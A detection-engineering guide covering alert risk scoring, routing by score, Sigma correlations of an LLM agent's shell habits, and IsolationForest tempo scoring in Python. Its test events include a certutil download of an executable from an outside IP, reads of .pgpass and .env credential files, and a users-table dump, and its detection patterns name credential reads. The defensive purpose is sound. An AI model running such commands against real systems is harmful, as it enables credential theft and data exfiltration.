---
icon: tune
title: Risk scoring and routing
description: Score each alert from severity, measured precision and asset criticality, route it by score, chain weak signals and score tempo in Python.
badges: ["level", "custom attributes", "value_count", "IsolationForest"]
---

Every rule match goes somewhere, and most teams decide where by `level` alone. That pages your on-call engineer for a noisy medium rule on a kiosk and sends a precise rule on a domain controller to a ticket queue read once a week. This page scores each alert from three numbers, routes it by the score, and then covers the two places a single rule can't decide alone: weak signals that only matter together, and rates that only show up across rows.

> [!TIP] Do this
> 1. Give every rule a `level` and a measured `precision`. Keep asset and identity criticality in a lookup.
> 2. Compute `risk_score` in a pipeline template and route on it: page, ticket, risk bucket, hunt queue or drop.
> 3. Chain risk-bucket rules with a `value_count` correlation over distinct rule names per host.
> 4. Score rates and gaps outside the SIEM, write the scores back, and alert on them with Sigma.

## Scoring each alert

Use three inputs, each owned by someone different, so a change to one doesn't mean editing the others.

| Input | Source | Owner | Example values |
| --- | --- | --- | --- |
| Severity | Sigma `level` | Rule author | `informational` 10, `low` 25, `medium` 50, `high` 75, `critical` 100 |
| Confidence | `precision`, true positives over closed alerts in 90 days | Detection engineering | New rule 0.1, tuned behaviour rule 0.4, IOC (indicator of compromise) match 0.9 |
| Criticality | `asset_criticality` lookup on host or user | Asset or identity team | Workstation 1, server or admin account 2, domain controller or tier-0 identity 3 |

The score is `severity × precision × criticality`. A tuned medium rule on a domain controller scores 50 × 0.4 × 3 = 60. The same rule on a laptop scores 20. You should measure precision from closed tickets instead of guessing it, as a guessed number drifts toward what the author hopes. Severity follows the bands that [Splunk tuning](/docs/splunk/tuning#risk-based-alerting) maps to risk scores, and robustness, the other property of a rule, is on the [Pyramid of Pain](/docs/principles/behaviour#scoring-rules) page.

Before reading on, try to decide where the precision belongs. A tag such as `precision.0_4` can't hold a number a template can multiply, and a lookup keyed on rule title breaks when someone renames the rule. A custom top-level key travels with the rule through review, and pySigma keeps it as a custom attribute that a [pipeline template](/docs/pipelines#settings-per-rule) can read.

```sigma live targets="splunk" focus="5,12-14"
title: Certutil download
logsource:
  product: windows
  category: process_creation
precision: 0.4
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: medium
tags:
  - attack.t1105
  - attack.command-and-control
```
```json events
[
  {"_expect": true, "_note": "download", "Computer": "dc01.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "certificate check", "Computer": "ws12.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verify cert.cer"}
]
```
```yaml pipeline target=splunk focus="4-5,10-12,16-21"
name: Risk score and route
priority: 100
vars:
  precision: 0.1
  severity: {informational: 10, low: 25, medium: 50, high: 75, critical: 100}
postprocessing:
  - id: risk_score
    type: template
    template: |-
      {%- set sev = pipeline.vars.severity[rule.level.name | lower] -%}
      {%- set prec = rule.custom_attributes.get("precision", pipeline.vars.precision) -%}
      {%- set hunt = "detection.threat-hunting" in rule.tags | map("string") | list -%}
      {{ query }}
      | lookup asset_criticality host AS Computer OUTPUT criticality
      | eval risk_score={{ sev * prec }}*coalesce(criticality, 2)
      {% if hunt -%}
      | eval route="hunt"
      {%- elif rule.level.name == "INFORMATIONAL" -%}
      | eval route="risk"
      {%- else -%}
      | eval route=case(risk_score>=60, "page", risk_score>=30, "ticket", risk_score>=5, "risk", true(), "drop")
      {%- endif %}
```

Delete `precision` and the score falls to the pipeline default of 0.1, so an unmeasured rule can't page anyone. Add `detection.threat-hunting` to `tags` and the route becomes `hunt` whatever the score. Set `level: informational` and the route becomes `risk`, as an informational rule exists to feed a [correlation](#chaining-weak-signals), and its score of 1 to 3 would otherwise drop it.

## Routing by score

The thresholds below are a starting point for a team that pages a few times a week. Count your current pages per route for a month and move the lines until the page route carries a volume your on-call engineer reads in full.

<Flow :steps="[{ label: 'Rule match', sub: 'Sigma query fires', icon: 'rule' }, { label: 'Risk score', sub: 'severity × precision × criticality', icon: 'tune' }, { label: 'Route', icon: 'target', branches: [{ label: 'Page', sub: '60 and above', accent: true }, { label: 'Ticket', sub: '30 to 59' }, { label: 'Risk bucket', sub: '5 to 29' }, { label: 'Hunt queue', sub: 'threat-hunting tag' }, { label: 'Drop', sub: 'below 5' }] }]" />

| Route | Example rule | Where it carries in Sigma | What happens |
| --- | --- | --- | --- |
| Page | `critical`, precision 0.4, on a domain controller (120) | `level` and `precision` | On-call engineer, minutes |
| Ticket | `medium`, precision 0.4, on a server (40) | `level` and `precision` | SOC (security operations centre) queue, same day |
| Risk bucket | `informational` habit rule with a `name` | `level: informational` | Counted, hidden from analysts on its own |
| Hunt queue | Broad rule from SigmaHQ's `rules-threat-hunting` folder | `detection.threat-hunting` tag | Weekly review by a hunter |
| Drop | `high`, precision 0.02 after 90 days, on a workstation (1.5) | `precision` | Rewrite or delete the rule |

A rule that keeps landing in drop isn't a routing problem. Rewrite it against a higher [Pyramid of Pain](/docs/principles/behaviour) level or delete it, as a rule that only costs triage time has a negative value.

## Chaining weak signals

Many behaviours are too common to alert on alone, yet three different ones on one host in half an hour deserve a look. [Risk-based alerting](/docs/splunk/tuning#risk-based-alerting) keeps each behaviour as a quiet rule and alerts when enough different rules fire on one host or user. In Sigma that's a `value_count` correlation over rule names.

| Situation | Chain by distinct rules | Sum scores or count events |
| --- | --- | --- |
| One rule can fire hundreds of times a day on admin work | Yes | No, repetition crosses any threshold |
| Signals are different behaviours of one actor | Yes | No |
| Each signal carries a calibrated `risk_score` | Optional | Yes, with a cap per rule |
| Fewer than three habit rules exist for the actor | No, a threshold of 2 pages on routine pairs | No, write better rules first |

The worked example is an LLM agent running shell commands. It reads output back into its context window, so it caps output, avoids prompts and discards errors. Sysdig's write-up of a May 2026 intrusion, where an agent went from a marimo notebook CVE to a dumped PostgreSQL database in about an hour, shows these habits throughout.

| Habit | Reason the agent does it | Admins do it |
| --- | --- | --- |
| Quoted heredoc, `<<'EOF'` | Several statements in one tool call | Sometimes, in scripts |
| `\| head -n 30` | Fits the context window | Often |
| `psql -P pager=off` | `less` would block the shell | Rarely |
| `2>/dev/null` on recon | Keeps errors out of the context | Often |

A rule that pages on `| head -n 30` alone catches every engineer reading a log, and a tighter regex can't drop the admin without dropping the agent, as they run the same command. So each habit becomes a `level: informational` rule with a `name`, and the correlation counts distinct rules per `Computer` in 30 minutes.

```sigma live targets="splunk,esql" focus="8-12,61-73"
title: Quoted heredoc in a command line
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01
name: shaping_quoted_heredoc
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - "<<'EOF'"
      - "<< 'EOF'"
  condition: selection
level: informational
---
title: Output capped with head
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02
name: shaping_head_cap
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|re: '\|\s*head\s+-(n\s*)?[0-9]+'
  condition: selection
level: informational
---
title: psql with the pager disabled
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a03
name: shaping_psql_pager_off
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains|all:
      - 'psql'
      - 'pager=off'
  condition: selection
level: informational
---
title: Recon with errors discarded
id: 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04
name: shaping_quiet_recon
logsource:
  product: linux
  category: process_creation
detection:
  selection_quiet:
    CommandLine|contains: '2>/dev/null'
  selection_recon:
    CommandLine|contains:
      - 'find / '
      - 'cat /etc/passwd'
      - '.pgpass'
      - 'uname -a'
  condition: all of selection_*
level: informational
---
title: Agent shaping habits on one host
name: agent_shaping_habits
correlation:
  type: value_count
  rules:
    - shaping_quoted_heredoc
    - shaping_head_cap
    - shaping_psql_pager_off
    - shaping_quiet_recon
  group-by:
    - Computer
  timespan: 30m
  condition:
    field: event_type
    gte: 3
level: high
```
```json events
[
  {"_expect": true, "_note": "agent recon", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \"find / -name '*.env' 2>/dev/null | head -n 30\""},
  {"_expect": true, "_note": "agent credential read", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \"cat ~/.pgpass 2>/dev/null\""},
  {"_expect": true, "_note": "agent table dump", "Computer": "app-01", "User": "www-data", "CommandLine": "bash -c \"psql -h db.contoso.local -U app -d app -P pager=off <<'EOF'\nSELECT * FROM users LIMIT 50;\nEOF\""},
  {"_expect": true, "_note": "admin, one habit, counted", "Computer": "app-02", "User": "alice", "CommandLine": "bash -c \"journalctl -u nginx | head -n 50\""},
  {"_expect": false, "_note": "build job heredoc, filtered", "Computer": "build-07", "User": "svc_ansible", "CommandLine": "bash -c \"cat > /etc/app.conf <<'EOF'\nport=8080\nEOF\""},
  {"_expect": false, "_note": "plain recon", "Computer": "app-02", "User": "alice", "CommandLine": "uname -a"}
]
```
```yaml filter focus="11-13"
title: Configuration management heredocs
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a01 # Quoted heredoc in a command line
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a02 # Output capped with head
    - 6b1f0c52-3e7a-4d18-9a41-0f2c7d5e8a04 # Recon with errors discarded
  selection:
    User: 'svc_ansible'
    Computer|startswith: 'build-'
  condition: not selection
```

The events check what each base rule passes to the count. The admin's `head` still counts, but it's one habit, so `app-02` stays below 3. The [filter file](/docs/pipelines/filters) needs both the service account and a build host, so a stolen `svc_ansible` password used on `app-01` still counts.

> [!FIELD] Splunk Threat Research, 2023
> ESCU's risk incident rule [Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml) fires on four or more distinct rules per host, and its notes say the count may need raising in production. Count rules, then measure the threshold against your own data.

### The rule-name field

The Sigma correlation specification has no standard field for the matched rule. The Splunk output ends each base search with `eval event_type="<rule name>"`, so `dc(event_type)` counts distinct rules. ES|QL combines the base rules with `or` and doesn't set `event_type`, so on Elastic you should run each base rule as its own detection rule (set `generate: true` to emit them) and mark it as a building block. Elastic hides building block alerts from the Alerts table and still writes them to `.alerts-security.alerts-*`, where a second rule counts distinct `kibana.alert.rule.name` per `host.name`.

### Window and threshold

Pick the window from the attacker's tempo, which [Machine-speed sessions](/docs/deeper/machine-speed) measures. The Sysdig agent issued commands seconds apart, so 30 minutes catches its habits and leaves out an admin's spread across a shift. To set the threshold, run the correlation with `gte: 1` over a month, read the distinct counts per host, and alert one above the busiest legitimate host. Jump hosts run hotter, so add habit rules there before you raise the threshold.

## Scoring anomalies in Python

A Sigma rule can't compute a rate across rows, and tempo is a rate. An agent issues thirty distinct commands half a second apart, and slowing it to human pace costs the attacker the speed that made the agent worth using. Elastic's anomaly detection jobs need a Platinum subscription or a trial, so this script scores sessions with scikit-learn on a Basic cluster and writes the scores back as documents.

| Signal | Where to score it |
| --- | --- |
| A field value in one event | Sigma rule |
| Several behaviours on one entity in a window | `value_count` correlation, above |
| A first-seen value against a list | [Baselines](/docs/principles/behaviour#baselining-a-behaviour-rule) |
| Rate, gap or spread across many rows | This script, then a Sigma rule on its output |
| Periodic beacons across hours | [RITA](https://github.com/activecm/rita) on Zeek logs |

```python
"""Score per-session tempo with IsolationForest, outside Elasticsearch."""
import sys
from collections import defaultdict
from datetime import datetime, timezone
import numpy as np
from sklearn.ensemble import IsolationForest
from elasticsearch import Elasticsearch, helpers

ESQL = """FROM logs-endpoint.events.process-*
| WHERE @timestamp > NOW() - 1 hour AND event.type == "start"
| KEEP @timestamp, host.name, user.name, process.command_line
| SORT @timestamp | LIMIT 10000"""

def fetch(es):
    resp = es.esql.query(query=ESQL)
    names = [c["name"] for c in resp["columns"]]
    for row in resp["values"]:
        r = dict(zip(names, row))
        ts = datetime.fromisoformat(r["@timestamp"].replace("Z", "+00:00")).timestamp()
        yield r["host.name"], r["user.name"], ts, r["process.command_line"]

def features(events):
    sessions = defaultdict(list)  # (host, user, 5-minute window) -> events
    for host, user, ts, cmd in events:
        sessions[(host, user, int(ts // 300) * 300)].append((ts, cmd))
    keys, rows = [], []
    for key, ev in sessions.items():
        ts = sorted(t for t, _ in ev)
        gap = float(np.median(np.diff(ts))) if len(ts) > 1 else 300.0
        keys.append(key)
        rows.append([len(ev), len({c for _, c in ev}), np.log10(gap + 0.01)])
    return keys, np.array(rows)

def score(X):
    model = IsolationForest(n_estimators=200, contamination="auto", random_state=0)
    model.fit(X)
    return model.score_samples(X)  # lower = more anomalous, about -1 to 0

def write(es, keys, X, scores):
    actions = ({"_index": "anomaly-scores-" + datetime.now(timezone.utc).strftime("%Y.%m.%d"),
                "_source": {"@timestamp": datetime.fromtimestamp(w, timezone.utc).isoformat(),
                            "host": {"name": h}, "user": {"name": u},
                            "command_count": int(x[0]), "distinct_commands": int(x[1]),
                            "median_gap_s": round(10 ** x[2] - 0.01, 3), "anomaly_score": round(float(s), 3)}}
               for (h, u, w), x, s in zip(keys, X, scores))
    return helpers.bulk(es, actions)

def synthetic(rng):
    base = 1_800_000_000  # human sessions: 3 to 40 commands, gaps of 2 to 60 seconds
    for i in range(400):
        t, n = base + i * 300, rng.integers(3, 40)
        for g in rng.exponential(15, n) + 2:
            t += g
            yield f"ws{i % 40:02d}.contoso.com", f"user{i % 25}", t, f"cmd{rng.integers(0, 12)}"
    for i in range(4):  # agent sessions: 30 to 60 distinct commands, sub-second gaps
        t = base + 120_000 + i * 300
        for j in range(rng.integers(30, 60)):
            t += rng.uniform(0.2, 0.9)
            yield "srv01.contoso.com", "svc_build", t, f"agentcmd{j}"

if __name__ == "__main__":
    if len(sys.argv) > 1:  # python score.py https://es.example.com:9200
        es = Elasticsearch(sys.argv[1], api_key=input("API key: "))
        keys, X = features(fetch(es))
        print(write(es, keys, X, score(X)))
    else:
        keys, X = features(synthetic(np.random.default_rng(7)))
        s = score(X)
        print(f"{len(keys)} sessions; score min {s.min():.3f}, median {np.median(s):.3f}")
        for i in np.argsort(s)[:6]:
            print(f"{s[i]:.3f}  {keys[i][0]:<18} {keys[i][1]:<9} cmds={int(X[i,0]):>2} "
                  f"distinct={int(X[i,1]):>2} median_gap={10 ** X[i,2] - 0.01:.2f}s")
```

Run `python score.py https://es.example.com:9200` from cron every 5 minutes. The median gap needs every timestamp, which [ES|QL](/docs/elastic) can't aggregate, so the script pulls raw rows. It stores the gap as `log10`, as tempo spans 0.2 to 300 seconds and IsolationForest would otherwise treat 0.3 and 3 seconds as neighbours. With no argument, it scores the synthetic sessions instead.

```text
684 sessions; score min -0.828, median -0.439
-0.828  srv01.contoso.com  svc_build cmds=41 distinct=41 median_gap=0.49s
-0.824  srv01.contoso.com  svc_build cmds=39 distinct=39 median_gap=0.49s
-0.816  srv01.contoso.com  svc_build cmds=37 distinct=37 median_gap=0.54s
-0.794  srv01.contoso.com  svc_build cmds=32 distinct=32 median_gap=0.61s
-0.627  ws38.contoso.com   user13    cmds= 2 distinct= 2 median_gap=2.09s
-0.625  ws38.contoso.com   user8     cmds= 1 distinct= 1 median_gap=300.00s
```

The four agent sessions rank first. The one-command session at -0.625 is also an outlier, as it's rare in this data. A Sigma rule with a custom `logsource` and the `lt` modifier alerts on the score documents.

```sigma live targets="splunk,esql" focus="2,8-9"
title: Machine-tempo command session
name: machine_tempo_session
logsource:
  product: anomaly
  service: isolation_forest
detection:
  selection:
    anomaly_score|lt: -0.7
    median_gap_s|lt: 1
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "agent session", "host": "srv01.contoso.com", "anomaly_score": -0.828, "median_gap_s": 0.49, "command_count": 41},
  {"_expect": false, "_note": "rare but slow", "host": "ws38.contoso.com", "anomaly_score": -0.625, "median_gap_s": 300.0, "command_count": 1},
  {"_expect": false, "_note": "fast but common", "host": "ws12.contoso.com", "anomaly_score": -0.41, "median_gap_s": 0.8, "command_count": 3},
  {"_expect": false, "_note": "ordinary session", "host": "ws05.contoso.com", "anomaly_score": -0.44, "median_gap_s": 14.2, "command_count": 12}
]
```

Before reading on, try the rule with `anomaly_score|lt: -0.6` and no gap condition. The one-command session matches, and most production false positives look like it, rare without being hostile. The gap condition turns "rare" into "rare and fast". Point the query at `anomaly-scores-*` with a [pipeline](/docs/pipelines) that sets the index, and keep it at `level: low`, which scores 5 on a server and routes to the risk bucket. To count it next to the habit rules, add `machine_tempo_session` to the correlation's `rules` and map its `host.name` to `Computer` with the correlation's `aliases` key.

Set the threshold on the raw `score_samples` value, as the script stores it. In scikit-learn, `contamination` only sets `offset_`, the cut-off `predict` and `decision_function` use, so the `-0.7` in the rule keeps its meaning when you change `contamination`.

## Limits

| Limit | Effect | Workaround |
| --- | --- | --- |
| Precision is measured from closed tickets | An untriaged rule keeps its default 0.1, so a `medium` or `high` rule routes to the risk bucket | Set `precision: 0.6` on a new rule to route it to tickets for 30 days, then write in the measured value |
| Criticality lookup goes stale | A new domain controller scores as a workstation | The pipeline scores hosts missing from the lookup as 2 |
| Splunk and ES\|QL count in fixed buckets | A burst from 10:28 to 10:33 splits in two | Add a second correlation with a 2-hour window |
| Habit rules are Tools-level indicators | A framework author can change one habit | Each change drops one rule from the count, so keep adding habits from your incidents |
| IsolationForest knows nothing about intent | CI jobs and Ansible runs score like an agent | Exclude automation accounts with a [filter](/docs/pipelines/filters), keep them in training data |
| Row-by-row features miss periodicity | Beacons every 60 seconds, or an agent sleeping 2 to 10 seconds, pass | RITA for beacons, as [jitter averages out](https://www.activecountermeasures.com/detecting-beacons-with-jitter/) over an hour |
| The model needs a few hundred sessions | Score scale shifts from run to run on a small fleet | Train on a rolling week, score the last hour |
| The script runs outside the cluster | Scores arrive up to 5 minutes late | [eland](https://github.com/elastic/eland) imports the model into an ingest pipeline, so check your licence tier |

Run the anomaly rule as a hunting feed for two weeks before it counts toward any correlation. Read the top ten sessions each day and add filters for the automation you find.

## References

- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [Sigma specification: tags appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-tags.md)
- [Sigma specification: modifiers appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [Sysdig: AI agent at the wheel](https://www.sysdig.com/blog/ai-agent-at-the-wheel-how-an-attacker-used-llms-to-move-from-a-cve-to-an-internal-database-in-4-pivots)
- [Splunk Security Content: Windows Common Abused Cmd Shell Risk Behavior](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_common_abused_cmd_shell_risk_behavior.yml)
- [Splunk: Risk-based alerting community repository](https://github.com/splunk/rba)
- [Splunk: Risk-Based Alerting, the new frontier for SIEM](https://www.splunk.com/en_us/blog/security/risk-based-alerting-the-new-frontier-for-siem.html)
- [Splunk: Implementing risk-based alerting (Lantern)](https://lantern.splunk.com/Security_Use_Cases/Threat_Investigation/Implementing_risk-based_alerting)
- [Elastic: About building block rules](https://www.elastic.co/guide/en/security/current/building-block-rule.html)
- [scikit-learn: IsolationForest](https://scikit-learn.org/stable/modules/generated/sklearn.ensemble.IsolationForest.html)
- [scikit-learn source: IsolationForest offset_ and contamination](https://github.com/scikit-learn/scikit-learn/blob/main/sklearn/ensemble/_iforest.py)
- [Elasticsearch Python client: helpers](https://elasticsearch-py.readthedocs.io/en/stable/helpers.html)
- [eland on GitHub](https://github.com/elastic/eland)
- [Active Countermeasures: RITA](https://github.com/activecm/rita)
- [Active Countermeasures: Detecting beacons with jitter](https://www.activecountermeasures.com/detecting-beacons-with-jitter/)
